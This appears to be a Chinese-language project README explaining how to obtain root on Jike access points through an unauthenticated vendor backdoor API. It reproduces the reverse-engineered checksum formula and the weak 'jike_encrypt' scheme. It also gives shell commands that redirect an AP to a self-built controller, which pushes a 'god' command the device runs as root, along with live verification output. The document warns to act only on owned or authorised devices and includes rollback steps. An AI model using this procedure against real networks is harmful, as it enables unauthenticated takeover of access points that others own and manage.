# 第二部分：root 的方法

[项目三大板块](../README.md) · [第一部分：免 root 弱信号剔除](no-root-weak-signal.md) · [第三部分：重启保持 root](root-ssh-persistence.md)

方法来自恩山集客AP固件root过程和后门接口
https://www.right.com.cn/forum/forum.php?mod=viewthread&tid=8489507&fromuid=145784
(出处: 恩山无线论坛)

**状态：已按原帖补齐，并在现场完成验证。** 本板块只做一件事：按原帖给出的后门接口，把 AP 的 AC 指向改成自己手上，让 AP 主动连上来，由"AC"下发命令，设备侧以 root 执行。它**不需要**已知的控制台口令，不需要 root，不需要真实 AC 设备，也**不重启** AP。

## 原帖信息

| 项目 | 内容 |
| --- | --- |
| 标题 | 集客 N3000 8.0_2024061700 固件的 root 过程和后门接口 |
| 出处 | 恩山无线论坛，帖子 ID `8489507`（链接见页首） |
| 涉及对象 | 集客 AP（原帖机型 N3000，固件 `8.0_2024061700`） |
| 作者 | 以原帖发帖人为准，本仓库不代署 |
| 原帖要点 | `apreport.lua` 对 AC 应答里的 `cmd.name == "god"` 分支执行 `jike_encrypt -d '<value>' > /tmp/string.sh; sh /tmp/string.sh`；把 `myap.private_ac` 改到自建 AC，即可让设备主动连上来并执行 AC 下发的命令 |

原帖正文需要登录论坛阅读，命令细节以本页现场复现结果为准。

## 支持的型号与固件

| 型号 | 固件 | 验证内容 | 日期 |
| --- | --- | --- | --- |
| N3000 | `8.0_2024061700` | 接口形态（Web 侧只监听 `443/tcp`，需 `--tls`） | 2026-12-01 |
| AX1800MI | `7.1_2022032400` | `accmd` 校验通过、配置写入、root 落地 | 2026-12-01 |
| AX5RM | `7.1_2022032400` | 同上 | 2026-12-01 |
| N3000 | `7.2_2022111500` | 同上 | 2026-12-01 |

系统环境：Linux `4.4.60` / `armv7l`，LuaJIT `2.1.0-beta3`。其余型号与固件未验证，不要因为同为"集客 AP"直接套用。

## 操作前提与所需文件

- 与 AP 的 `80/tcp`（`8.0` 固件为 `443/tcp`）可达，且 AP 到本机 `60650/tcp` 回连可达（`apreport.lua` 中端口写死 `60650`）。
- 已知目标 AP 的型号串与 MAC（AC 台账 `apsearch` 的 `model` / `mac` 两列即为此用途）。
- 一份配置包作为写入载体：控制台导出的 `<config_str>base64(zlib(json))</config_str>` 结构（`tools/microac/microac_root.py backup` 导出，同时是回滚包）。
- Python 3.10+，只用标准库；无第三方依赖，不分发厂商二进制。
- 一台可与 AP 路由可达的机器监听 `60650`，即"自建 AC"。

第二板块的 `accmd` 环节本身免认证，不依赖第一板块的 Web 部署通道；配置包导出属于第一板块的既有通道，两件事不要混为一谈。

## 原理：免认证的 microAC 后门接口

设备侧 `/tmp/lua_api/api_microac.lua` 导出的两条路由由 Web 框架直接暴露，不校验登录态：

```
GET  /cgi-bin/api/admin/microac/getrandom
POST /cgi-bin/api/admin/microac/accmd
```

### 1. 取随机数

```
GET /cgi-bin/api/admin/microac/getrandom
{"ret":1,"msg":"get random code","random":"4c9b7879-704c-40"}
```

处理逻辑是 `readfile("/tmp/microac/random.txt")`，为空时取 `readfile("/proc/sys/kernel/random/uuid", 16)` 写回该文件。同一台设备在随机数被消费前重复请求返回同一个值。

### 2. 校验码

`action_accmd` 的比对逻辑（由设备端 `lua -b -l /tmp/lua_api/api_microac.lua` 反汇编还原）：

```lua
v5 = readfile("/tmp/microac/random.txt")
v6 = cu:get("system", "myap", "lanmac") or "00:00:00:00:00:00"
v7 = arg2.apmodel                              -- 设备自身型号，取自 oeminfo APMODEL_AS
if sumhexa( v7 .. "=" .. v5 .. "-" .. v6 ) ~= arg.checksum then
    return {ret = 0, msg = "校验码错误"}
```

`sumhexa` 定义在设备自带的 `/usr/lib/lua/md5.lua`，即标准 MD5 十六进制摘要。因此：

```
checksum = md5( <型号> .. "=" .. <random> .. "-" .. <MAC> )
```

三个输入都拿得到：`random` 由 `getrandom` 明文下发，型号与 MAC 是设备自身标识。校验码不覆盖 `data`，载荷内容不参与校验。

### 3. 下发与落点

校验通过后依次执行：删除 `/tmp/microac/random.txt`；`uci` 置 `myap.sos=no`、`myap.hasac=no`、删除 `myap.acip` 并 `commit`；`writefile("/tmp/microac/updatecf", data)`。`data` 是 `jike_encrypt()` 后的配置包，由设备侧 `jike_encrypt -d` → 去 base64 → 解压 → `json.decode` → `config_restore` 逐字段写入 uci。`myap.private_ac` 是合法字段，写进去即完成 AC 改指向。

`jike_encrypt` 的结构为 `base64( K(6B) ‖ base64(明文) XOR K 循环 )`，密钥明文写在头部，任何人均可加密出合法密文。

### 4. AC 侧回包

AP 按 `myap.acurl`（形如 `http://<AC>:60650/acreport`）POST 上报体，AC 应答：

```json
{"ret":1,"fingerprint":"<回显>","config_md5":"<回显>","checksum":"<md5(型号+md5(MAC)[:20])>","cmd":{"name":"god","value":"<jike_encrypt 密文>"}}
```

`cmd` 缺省即不下发。此处 `checksum` 是**上报通道**的校验，公式与上面同构、输入不同（`md5(型号 .. md5(MAC)[:20])`），两者不要混用。

## root 操作步骤

脚本：[tools/microac/microac_root.py](../tools/microac/microac_root.py)（设备侧接口客户端）、[tools/microac/acd_god.py](../tools/microac/acd_god.py)（自建 AC）。

```sh
# 0) 只读探测：确认接口暴露，并验证校验式命中（发惰性明文，不改配置）
python3 tools/microac/microac_root.py probe 198.51.101.141 \
        --apmodel AX1800MI --lanmac 02:00:00:00:00:07

# 1) 导出目标当前配置包（回滚包，保留）
python3 tools/microac/microac_root.py backup 198.51.101.141 --out ap141.bin

# 2) 改 AC 指向并下发（--patch-ac 改写 myap.private_ac，落盘前回读自校验）
python3 tools/microac/microac_root.py config 198.51.101.141 \
        --apmodel AX1800MI --lanmac 02:00:00:00:00:07 \
        --data-file ap141.bin --patch-ac 198.51.101.185 --yes

# 3) 起自建 AC，等 AP 上报（现场约 60 s 一个周期）
python3 tools/microac/acd_god.py --payload-file payload.sh \
        --only-ip 198.51.101.141 --apply

# 4) 回切：恢复第 1 步的配置包，或在 root shell 里改回 uci（见"恢复方法"）
```

`probe` 与 `acd_god.py` 默认都是 dry-run：`probe` 用惰性明文（解包后不是合法配置包，不会被应用），`acd_god.py` 不加 `--apply` 时回包不含 `cmd`。

**`probe` 命中校验后不是零副作用。** 校验通过即执行 `accmd` 处理函数本体：删除 `/tmp/microac/random.txt`、置 `myap.sos=no`、`myap.hasac=no`、删除 `myap.acip` 并 `commit`、写 `/tmp/microac/updatecf`。惰性明文只保证配置不被改写，**标志位与 `acip` 会被清掉**，设备随即脱离原 AC 注册通道。`probe` 之后必须按"恢复方法"回切，逐台确认 `hasac=yes`、`acurl` 与 apreport 进程在跑。

7.x 固件没有 `pkill` 与 `nohup`，也没有 procd 服务单元，`apreport` 被停掉后用固件自带 busybox 守护拉起：

```sh
/sbin/start-stop-daemon -S -b -m -p /tmp/run/apreport.pid -x /usr/bin/lua -- /tmp/jike/apreport.lua
logread | grep apreport | tail -6      # 应出现 local ac:http://<真实 AC>:60650/acreport [...][cost x.xms]
```

`system.myap.aconline` 是**云端绑定**标志（日志里的"AP未在云端绑定(cache)"），未绑定云端的设备一直是 `offline`，不能用它判断本地 AC 注册是否恢复；以 apreport 日志与 AC 侧台账为准。

载荷写 root 口令时不要写进仓库：`--pass-from-env` 从环境变量 `JK_ROOT_PASSWORD` 读取，`--salt` 缺省随机，脚本不内置口令。

## 登录方式、端口与验证方法

| 项目 | 实测值 |
| --- | --- |
| 服务 | 固件内置 Dropbear（7.x 固件二进制被改名为 `/bin/oem.lua`，按调用名判断行为） |
| 端口 | TCP `10022`（固件固定） |
| 账号 | `root` + 现场口令，脚本不内置口令 |
| 生效时间 | 载荷由 `apreport` 收到回包后立即执行 |
| 验证 | `id -u` = 0；`grep -c '<salt>' /etc/shadow` = 1；AC 台账该 AP 的状态变化 |

`10022` 由载荷临时拉起，**不随开机自启**。需要重启后仍能登录，见[第三部分：重启保持 root](root-ssh-persistence.md)。

## 重启后是否保留 root

原帖未展开这一段。现场观察：`/etc/shadow` 的改动在 7.x / 8.0 设备上重启后保留；`10022` 的 SSH 服务在重启后消失，需要重新下发载荷或按第三部分接成开机服务。

## 恢复方法

`accmd` 在校验通过后会清掉 `myap.sos`、`myap.hasac`、`myap.acip`（厂商按"配置重建"处理），并把整份配置写进 `/tmp/microac/updatecf`。收口：

```sh
uci set system.myap.private_ac='<真实 AC>'
uci set system.myap.acip='<真实 AC>'
uci set system.myap.hasac='yes'
uci commit system
sed -i 's#<自建 AC>#<真实 AC>#g' /tmp/hasac /tmp/config.json
pkill -f 'apreport\.lua'          # 超级进程会重新拉起并读取新配置
```

`/tmp/hasac` 与 `/tmp/config.json` 要一起改：`apreport` 启动时会用 `/tmp/config.json` 的值重写 `/tmp/hasac`，只改前者会在下次开机被打回。恢复第 1 步导出的配置包（控制台配置恢复）同样有效，代价是 AP 重启。

## 已知限制

- `8.0_2024061700`（N3000）Web 侧只监听 `443/tcp`，HTTP 会 302 到 HTTPS，需要 `--tls`。
- AP 上报地址取 `myap.acurl`。若该字段指向公网云 AC，只改 `private_ac` 不会回连，需要一并改写。
- 现场一台 `198.51.101.67` 在 AC 台账长期 `online=no`、本机侧不可达，本方法未覆盖该台。
- `accmd` 的校验不覆盖 `data`，意味着任何知道型号与 MAC 的人都能构造合法请求；这是接口本身的设计，不是本实现的缺陷。

## 验证记录

`probe` 在 `198.51.101.141`（AX1800MI `7.1_2022032400`）的实测输出：

```text
getrandom #1 -> HTTP 200 random='4c9b7879-704c-40'
  try mac#0       checksum=f66d4519f8bf714a7783a86a8b1d99ce
  accmd -> HTTP 200 {"ret":1,"msg":"Update configuration of micro AC"}
[结论] 校验式命中：mac#0 -> ret=1，random 已被消费（已进入 updatecf 分支）
  checksum = md5('AX1800MI=4c9b7879-704c-40-02:00:00:00:00:07')
```

判定依据：`ret=1` 且第二次 `getrandom` 返回新值，说明处理函数已执行到 `remove("/tmp/microac/random.txt")` 之后，即校验通过。

逐台操作与回切记录：[2026-12-01 第二段 root 现场记录](field-record-2026-12-01-root-stage2.md)。校验式与载荷构造的离线测试：[tests/test_microac.py](../tests/test_microac.py)。

## 风险须知

本方法以 root 身份改写 AP 的运行配置并改变其管理归属，会让设备从原 AC 掉线。请只在**你自己拥有或已获得书面授权**的设备上操作：先跑 `probe` 确认接口与校验式（注意它命中后会清 `sos`/`hasac`/`acip`，见上文），保留导出的配置包作为回滚包，逐台串行、逐台验证，完成后按上文回切并确认 apreport 已回到真实 AC。第一板块的弱信号功能不需要本方法，可直接使用。
